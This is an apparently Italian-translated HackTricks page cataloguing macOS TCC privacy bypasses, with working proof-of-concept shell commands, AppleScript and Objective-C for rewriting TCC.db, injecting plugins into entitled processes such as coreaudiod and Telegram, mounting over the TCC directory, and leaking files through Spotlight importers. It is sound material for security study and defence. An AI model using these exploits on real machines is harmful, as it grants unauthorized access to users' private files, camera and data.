# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Aggiramenti di TCC su macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Per informazioni sull’archiviazione delle autorizzazioni TCC e sull’attribuzione del mittente/destinatario di Automazione, consulta la [panoramica di TCC su macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Per funzionalità

### <span class="translation-source-anchor" id="write-bypass"></span>Aggiramento della scrittura

Non si tratta di un aggiramento, è semplicemente il modo in cui funziona TCC: **non protegge dalla scrittura**. Se Terminale **non ha accesso per leggere la Scrivania di un utente, può comunque scriverci**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

Al nuovo **file** viene aggiunto l’**attributo esteso `com.apple.macl`** per consentire all’**app che lo ha creato** di leggerlo.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Clickjacking di TCC

È possibile **posizionare una finestra sopra la richiesta di TCC** per indurre l’utente ad **accettarla** senza che se ne accorga. Puoi trovare una PoC in [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Richiesta TCC con un nome arbitrario

Un utente malintenzionato può **creare app con qualsiasi nome** (ad es. Finder, Google Chrome...) nel file **`Info.plist`** e far loro richiedere l’accesso a una posizione protetta da TCC. L’utente penserà che a richiedere questo accesso sia l’applicazione legittima.\
Inoltre, è possibile **rimuovere l’app legittima dal Dock e sostituirla con quella falsa**, così, quando l’utente fa clic su quella falsa (che può usare la stessa icona), questa potrebbe avviare quella legittima, chiedere le autorizzazioni TCC ed eseguire un malware, facendo credere all’utente che sia stata l’app legittima a richiedere l’accesso.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Ulteriori informazioni e PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Aggiramento tramite SSH

Per impostazione predefinita, un accesso tramite **SSH aveva «Accesso completo al disco»**. Per disabilitarlo, è necessario che sia presente nell’elenco, ma disattivato (rimuoverlo dall’elenco non elimina tali privilegi):<sup>[[2]](#references)</sup>

![Richiesta TCC con un nome arbitrario - Aggiramento tramite SSH: per impostazione predefinita, un accesso tramite SSH aveva «Accesso completo al disco». Per disabilitarlo, è necessario che sia presente nell’elenco, ma disattivato (rimuoverlo...](<../../../../../images/image (1077).png>)

Qui puoi trovare esempi di alcuni **malware che sono riusciti ad aggirare questa protezione**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Nota che ora, per poter abilitare SSH, è necessario concedergli **Accesso completo al disco**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Gestione delle estensioni - CVE-2022-26767

L’attributo **`com.apple.macl`** viene assegnato ai file per concedere a una **determinata applicazione l’autorizzazione a leggerli.** Questo attributo viene impostato quando si **trascina\&e rilascia** un file su un’app, oppure quando un utente fa **doppio clic** su un file per aprirlo con l’**applicazione predefinita**.

Pertanto, un utente potrebbe **registrare un’app dannosa** per gestire tutte le estensioni e chiamare Launch Services per **aprire** qualsiasi file (in questo modo, all’app dannosa verrà concesso l’accesso in lettura).<sup>[[23]](#references)</sup>

### iCloud

Con l'entitlement **`com.apple.private.icloud-account-access`** è possibile comunicare con il servizio XPC **`com.apple.iCloudHelper`** , che **fornisce token iCloud**.

**iMovie** e **GarageBand** disponevano di questo entitlement e di altri che lo consentivano.

Per maggiori **informazioni** sull'exploit per **ottenere token iCloud** tramite quell'entitlement, consulta il talk: [**#OBTS v5.0: «What Happens on your Mac, Stays on Apple's iCloud?!» - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Fuga di dati dagli importer di Spotlight tramite i nomi delle notifiche Darwin

Un importer di Spotlight può leggere il file che Spotlight passa alla sua callback `GetMetadataForFile`, anche quando un normale processo senza Accesso completo al disco non può leggerlo. A differenza dell'[iniezione di codice in un processo autorizzato da TCC](../macos-tcc-credential-and-data-theft.md), questo richiede un accesso iniziale locale che consenta di installare un importer e che si verifichi un evento di indicizzazione di Spotlight corrispondente. L'importer è isolato in una sandbox, ma le notifiche Darwin contenenti solo il nome possono trasmettere byte a un listener esterno a tale sandbox. Questo è un canale di fuga di dati, non un modo per ottenere privilegi di root o accedere arbitrariamente ai file dall'importer.<sup>[[24]](#references)</sup>

Dichiara il tipo di file di destinazione in `CFBundleDocumentTypes` → `LSItemContentTypes` nel file `Info.plist` dell'importer, quindi installa il bundle in `~/Library/Spotlight/` o in `Contents/Library/Spotlight/` di un'app. Verifica la registrazione con `mdimport -L`. La [sezione sugli importer di Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) descrive la posizione dei bundle e la corrispondenza dei tipi di file. L'importer riceve solo i file per i quali Spotlight lo seleziona; in genere, un importer esistente ha la precedenza. Su macOS 26 Tahoe, nei test riportati `mdimport -i` non forzava in modo affidabile l'indicizzazione ricorsiva immediata, mentre `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` richiedeva la nuova importazione degli UTI dichiarati da quell'importer.<sup>[[24]](#references)</sup>

Per testare il canale, avvia un listener fuori dalla sandbox con `notifyutil -w TEST_TEST_TEST`, quindi invia una notifica con `CFNotificationCenterGetDarwinNotifyCenter()` e oggetto `NULL`, senza `userInfo`. A differenza di una notifica distribuita con un payload `userInfo`, la notifica Darwin contiene solo il nome. Per i dati binari, registra il listener esterno per i nomi decimali da `0` a `255` usando `notify_register_dispatch`; associa la registrazione di ciascuna callback al valore del byte corrispondente. All'interno di `GetMetadataForFile`, leggi solo il `pathToFile` fornito da Spotlight e invia ogni byte come nome di notifica decimale:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Il listener ricostruisce la sequenza di byte, anziché leggere direttamente il file protetto da TCC. La PoC pubblicata ha recuperato i primi 64 byte di `knowledgeC.db` da un terminale senza FDA, con SIP attivo su macOS 26. Questo metodo ha una larghezza di banda ridotta e non è affidabile per copiare grandi quantità di dati: Spotlight potrebbe non indicizzare o reindicizzare il file di destinazione e le istanze simultanee dell'importer possono intrecciare i flussi di notifiche. Per altri meccanismi che superano i confini della sandbox, consulta [Debug e bypass della sandbox di macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/).<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automazione

Un'app con il permesso **`kTCCServiceAppleEvents`** potrà **controllare altre app**. Ciò significa che potrebbe **abusare dei permessi concessi alle altre app**.<sup>[[2]](#references)</sup>

Per ulteriori informazioni sugli AppleScript, consulta:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Per esempio, se un’app dispone dell’**autorizzazione di automazione per `iTerm`**, come in questo caso, in cui **`Terminal`** ha accesso a iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Per iTerm

Terminale, che non dispone dell’accesso completo al disco (FDA), può chiamare iTerm, che ne dispone, e usarlo per eseguire azioni:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Per Finder

Oppure, se un’app ha accesso a Finder, potrebbe eseguire uno script come questo:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>In base al comportamento dell’app

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Il **demone tccd** dello spazio utente utilizzava la variabile **`HOME`** di **ambiente** per accedere al database TCC degli utenti da: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Secondo [questo post su Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) e poiché il demone TCC viene eseguito tramite `launchd` nel dominio dell’utente corrente, è possibile **controllare tutte le variabili di ambiente** che gli vengono passate.<sup>[[19]](#references)</sup>\
Pertanto, un **aggressore potrebbe impostare la variabile di ambiente `$HOME`** in **`launchctl`** affinché punti a una **directory** **controllata**, **riavviare** il demone **TCC** , e poi **modificare direttamente il database TCC** per concedersi **tutte le autorizzazioni TCC disponibili** senza mai chiedere conferma all’utente finale.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Note

Note poteva accedere a posizioni protette da TCC, ma una nota appena creata veniva **salvata in una posizione non protetta**. Di conseguenza, un aggressore poteva chiedere a Note di copiare un file protetto in una nota e poi accedere ai dati risultanti dalla posizione non protetta:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### CVE-2021-30782 - Translocation

Il binario `/usr/libexec/lsd`, insieme alla libreria `libsecurity_translocate`, disponeva dell’autorizzazione `com.apple.private.nullfs_allow`, che gli consentiva di creare un mount **nullfs** , e dell’autorizzazione `com.apple.private.tcc.allow` con **`kTCCServiceSystemPolicyAllFiles`** per accedere a tutti i file.

Era possibile aggiungere l’attributo di quarantena a «Library», chiamare il servizio XPC **`com.apple.security.translocation`** e quindi ottenere la mappatura di Library in **`$TMPDIR/AppTranslocation/d/d/Library`** , dove tutti i documenti contenuti in Library potevano essere **consultati**.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Race condition su un symlink di FileProvider

Le app che delegano le operazioni sui file a un **helper con privilegi elevati** (in questo caso **`fileproviderd`** / `Files.app`) copiano o spostano elementi **per conto dell’utente**, quindi la copia viene eseguita con i privilegi dell’helper anziché con quelli del chiamante.

Jamf Threat Labs ha dimostrato che è possibile **sfruttare una race condition** nella convalida del symlink eseguita prima dell’operazione: invece di creare il symlink sull’**ultimo** componente del percorso (che viene verificato), l’aggressore sostituisce una directory **intermedia** del percorso **dopo che la copia è già iniziata**. L’helper con privilegi elevati segue quindi il collegamento controllato dall’aggressore e legge o scrive in posizioni protette da TCC **senza mai mostrare una richiesta di autorizzazione**.<sup>[[5]](#references)</sup>

Le directory il cui percorso **non** è protetto da un UUID casuale (ad esempio `~/Library/Mobile Documents/com~apple~CloudDocs`) sono gli obiettivi più facili, perché l’aggressore può prevedere il percorso completo necessario per sfruttare la race condition.

> [!TIP]
> Ecco lo schema generico da cercare: **qualsiasi processo privilegiato che risolve un percorso più di una volta** (controllo e poi uso, oppure `rename()`/`copyfile()` che risolvono separatamente origine e destinazione) può subire una race se si sostituisce una directory nel mezzo del percorso. Solo `O_NOFOLLOW_ANY`, `openat()` su un file descriptor di directory già aperto oppure `realpath()` + una nuova convalida chiudono davvero la finestra.

Maggiori informazioni nell'[**articolo di Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

È possibile compilare `libsqlite3` con `SQLITE_ENABLE_SQLLOG`, che aggiunge un hook di logging controllato da variabili d'ambiente ([`test_sqllog.c` upstream](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – per **ogni database aperto**, una **copia del file del database** e un log delle istruzioni SQL vengono scritti in `path` (la directory deve già esistere).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – crea una **nuova copia ogni volta** che un DB viene aperto/allegato, invece di riutilizzarne una.
- **`SQLITE_SQLLOG_CONDITIONAL`** – registra una connessione solo se accanto al DB principale esiste un file `<database>-sqllog`.

Se riesci a iniettare questa variabile in un processo che ha **FDA** e apre database SQLite, il processo **copierà tranquillamente quei database protetti** in una directory sotto il tuo controllo. Poiché il nome del file di destinazione deriva da dati controllati dall'aggressore, un **link simbolico creato nella destinazione** trasforma la stessa primitiva in una **scrittura arbitraria di file** con i privilegi del processo di destinazione.

### **SQLITE_AUTO_TRACE**

Se la variabile d'ambiente **`SQLITE_AUTO_TRACE`** è impostata, la libreria **`libsqlite3.dylib`** inizierà a **registrare** tutte le query SQL. Molte applicazioni usavano questa libreria, quindi era possibile registrare tutte le loro query SQLite.<sup>[[22]](#references)</sup>

Diverse applicazioni Apple usavano questa libreria per accedere a informazioni protette da TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Ricerca di scritture su file attivate da variabili d'ambiente

Le due voci precedenti sono esempi della stessa tecnica generica, e vale la pena cercarne altri: **i framework caricati nelle app con privilegi TCC spesso espongono variabili d'ambiente di debug/logging che fanno sì che il processo crei un file in un percorso controllato dal chiamante**.

Procedura per trovarle:

1. Scegli un obiettivo con FDA o un altro permesso TCC interessante (`Music`, `TV`, `Terminal`, agenti MDM...) ed elenca i framework a cui è collegato (`otool -L`, `vmmap`).
2. Cerca con grep stringhe `getenv` in quei framework: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Imposta le variabili candidate tramite `launchctl setenv NAME /path/you/control`, avvia l'app e osserva cosa fa sul filesystem con `fs_usage -w -f filesys <pid>` o `sudo fs_usage | grep <path>`.
4. Se il processo **crea o rinomina** un file nella tua directory, hai una primitiva di scrittura: punta la destinazione a un link simbolico (oppure sfrutta una race su una directory intermedia, come in CVE-2024-44131 sopra) per reindirizzarla a `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Ci sono due fattori limitanti. Primo, **le variabili `DYLD_*` vengono ignorate dai binari con hardened runtime** , a meno che l'app non includa l'entitlement [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) ("un valore booleano che indica se l'app può essere influenzata dalle variabili d'ambiente del linker dinamico, che possono essere usate per iniettare codice nel processo dell'app") — vedi anche [Notarization: il runtime hardened](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Secondo, Apple rimuove le singole variabili di debug dei framework quando vengono segnalate, quindi una variabile che funzionava in una versione di macOS spesso non è più disponibile nella successiva. Se un’app si rifiuta silenziosamente di avviarsi dopo che ne hai impostata una, considera tale variabile già filtrata.<sup>[[7]](#references)[[8]](#references)</sup>

Consulta [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) per la tecnica equivalente con le variabili del linker.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Scrivania remota Apple

Come root, potresti abilitare questo servizio e l’**agente ARD avrebbe accesso completo al disco** , cosa di cui un utente potrebbe poi abusare per fargli copiare un nuovo **database TCC dell’utente**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Tramite **NFSHomeDirectory**

TCC usa un database nella cartella HOME dell’utente per controllare l’accesso alle risorse specifiche dell’utente, in **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Pertanto, se l’utente riesce a riavviare TCC con una variabile d’ambiente $HOME che punta a una **cartella diversa**, potrebbe creare un nuovo database TCC in **/Library/Application Support/com.apple.TCC/TCC.db** e indurre TCC a concedere qualsiasi autorizzazione TCC a qualsiasi app.

> [!TIP]
> Nota che Apple usa l’impostazione memorizzata nel profilo dell’utente nell’attributo **`NFSHomeDirectory`** per il **valore di `$HOME`**, quindi, se comprometti un’applicazione con i permessi per modificare questo valore (**`kTCCServiceSystemPolicySysAdminFiles`**), puoi **trasformare in arma** questa opzione per aggirare TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Utility Directory](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

Il **primo POC** usa [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) e [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) per modificare la cartella **HOME** dell’utente.

1. Ottieni un blob _csreq_ per l’app di destinazione.
2. Inserisci un file _TCC.db_ falso con l’accesso richiesto e il blob _csreq_ .
3. Esporta la voce dell’utente in Directory Services con [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Modifica la voce in Directory Services per cambiare la directory home dell’utente.
5. Importa la voce modificata in Directory Services con [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Arresta il processo _tccd_ dell’utente e riavvialo.

Il secondo POC usava **`/usr/libexec/configd`** , che aveva `com.apple.private.tcc.allow` con il valore `kTCCServiceSystemPolicySysAdminFiles`.\
Era possibile eseguire **`configd`** con l’opzione **`-t`** , che consentiva a un aggressore di specificare un **bundle personalizzato da caricare**. Pertanto, l’exploit **sostituisce** il metodo **`dsexport`** e **`dsimport`** per cambiare la directory home dell’utente con un’iniezione di codice in **`configd`**.

Per ulteriori informazioni, consulta il [**rapporto originale**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Tramite l’iniezione di processi

Esistono diverse tecniche per iniettare codice in un processo e abusare dei relativi privilegi TCC:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Inoltre, la tecnica di iniezione di processi più comune per aggirare TCC consiste nell’utilizzo di **plug-in (caricamento di librerie)**.\
I plug-in sono codice aggiuntivo, solitamente sotto forma di librerie o plist, che vengono **caricati dall’applicazione principale** e vengono eseguiti nel suo contesto. Pertanto, se l’applicazione principale aveva accesso a file soggetti a restrizioni TCC (tramite autorizzazioni o diritti concessi), anche il **codice personalizzato vi avrà accesso**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Utility Directory

L’applicazione `/System/Library/CoreServices/Applications/Directory Utility.app` aveva il diritto **`kTCCServiceSystemPolicySysAdminFiles`**, caricava plug-in con estensione **`.daplug`** e **non aveva l’ambiente di runtime hardened** .

Per sfruttare questa CVE, **`NFSHomeDirectory`** viene **modificata** (abusando del diritto precedente) per **assumere il controllo del database TCC dell’utente** e aggirare TCC.

Per ulteriori informazioni, consulta il [**rapporto originale**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Il binario **`/usr/sbin/coreaudiod`** aveva i diritti `com.apple.security.cs.disable-library-validation` e `com.apple.private.tcc.manager`. Il primo **consentiva l’iniezione di codice** , mentre il secondo gli permetteva di **gestire TCC**.

Questo binario consentiva di caricare **plug-in di terze parti** dalla cartella `/Library/Audio/Plug-Ins/HAL`. Era quindi possibile **caricare un plug-in e abusare delle autorizzazioni TCC** con questo PoC:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Per ulteriori informazioni, consulta il [**rapporto originale**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Plug-in del livello di astrazione del dispositivo (DAL)

Le applicazioni di sistema che aprono il flusso della videocamera tramite Core Media I/O (app con **`kTCCServiceCamera`**) caricano **nel processo questi plug-in** , situati in `/Library/CoreMediaIO/Plug-Ins/DAL` (non soggetta alle restrizioni di SIP).

È sufficiente memorizzarvi una libreria con il consueto **costruttore** per **iniettare codice**.

Diverse applicazioni Apple erano vulnerabili a questo problema.

### Firefox

L’applicazione Firefox disponeva dei diritti `com.apple.security.cs.disable-library-validation` e `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Per ulteriori informazioni su come sfruttare facilmente questa vulnerabilità, [**consulta il rapporto originale**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Il binario `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` aveva i diritti **`com.apple.private.tcc.allow`** e **`com.apple.security.get-task-allow`**, che consentivano di iniettare codice nel processo e di utilizzare i privilegi TCC.

### CVE-2023-26818 - Telegram

Telegram aveva le autorizzazioni **`com.apple.security.cs.allow-dyld-environment-variables`** e **`com.apple.security.cs.disable-library-validation`**, quindi era possibile abusarne per **ottenere l'accesso alle sue autorizzazioni** , ad esempio per registrare con la fotocamera. Puoi [**trovare il payload nell'analisi tecnica**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Nota: per usare la variabile d'ambiente per caricare una libreria, è stato creato un **plist personalizzato** per iniettarla ed è stato usato **`launchctl`** per avviarla:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Tramite invocazioni di open

È possibile invocare **`open`** anche in modalità sandbox

### <span class="translation-source-anchor" id="terminal-scripts"></span>Script di Terminale

È piuttosto comune concedere a Terminale l'**Accesso completo al disco (FDA)**, almeno sui computer utilizzati da persone esperte di tecnologia. Inoltre, è possibile eseguire script **`.terminal`** tramite Terminale.

Gli script **`.terminal`** sono file plist come questo, con il comando da eseguire nella chiave **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Un'applicazione potrebbe scrivere uno script di Terminale in un percorso come /tmp e avviarlo con un comando come:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Tramite il montaggio

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - elusione di TCC e escalation dei privilegi tramite mount_apfs

**Qualsiasi utente** (anche senza privilegi) può creare e montare uno snapshot di Time Machine e **accedere a TUTTI i file** di quello snapshot.\
L'**unico privilegio** necessario è che l'applicazione utilizzata (come `Terminal`) disponga dell'accesso **Accesso completo al disco** (FDA) (`kTCCServiceSystemPolicyAllfiles`), che deve essere concesso da un amministratore.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Una spiegazione più dettagliata è disponibile nel [**rapporto originale**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 e CVE-2021-30808 - Montaggio sopra il file TCC

Anche se il file DB di TCC è protetto, era possibile **montare sopra la directory** un nuovo file TCC.db:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Consulta l'**exploit completo** nell'[**analisi tecnica originale**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

